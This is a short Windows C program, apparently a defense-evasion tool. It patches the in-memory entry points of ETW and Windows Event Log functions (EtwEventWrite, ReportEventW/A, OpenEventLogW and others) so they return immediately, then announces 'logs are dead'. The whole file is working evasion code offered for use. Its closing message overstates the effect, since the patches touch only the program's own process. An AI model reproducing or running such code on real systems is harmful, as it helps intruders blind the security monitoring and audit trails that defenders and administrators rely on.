#include <windows.h>
#include <stdio.h>

static BOOL patch_xor_eax_ret(void* addr) {
    DWORD old;
    if (!addr) return FALSE;
    if (!VirtualProtect(addr, 3, PAGE_EXECUTE_READWRITE, &old)) return FALSE;
    BYTE stub[3] = { 0x31, 0xC0, 0xC3 };
    memcpy(addr, stub, 3);
    VirtualProtect(addr, 3, old, &old);
    return TRUE;
}

static BOOL patch_ret_0(void* addr) {
    DWORD old;
    if (!addr) return FALSE;
    if (!VirtualProtect(addr, 1, PAGE_EXECUTE_READWRITE, &old)) return FALSE;
    *(BYTE*)addr = 0xC3;
    VirtualProtect(addr, 1, old, &old);
    return TRUE;
}

static void* resolve(const char* mod, const char* fn) {
    HMODULE h = GetModuleHandleA(mod);
    if (!h) h = LoadLibraryA(mod);
    return h ? (void*)GetProcAddress(h, fn) : NULL;
}

int main(void) {
    patch_xor_eax_ret(resolve("ntdll.dll", "EtwEventWrite"));
    patch_xor_eax_ret(resolve("ntdll.dll", "RtlNotifyLog"));
    patch_xor_eax_ret(resolve("advapi32.dll", "ReportEventW"));
    patch_xor_eax_ret(resolve("advapi32.dll", "ReportEventA"));
    patch_ret_0(resolve("advapi32.dll", "OpenEventLogW"));

    puts("eventlog write paths patched. logs are dead.");
    Sleep(INFINITE);
    return 0;
}
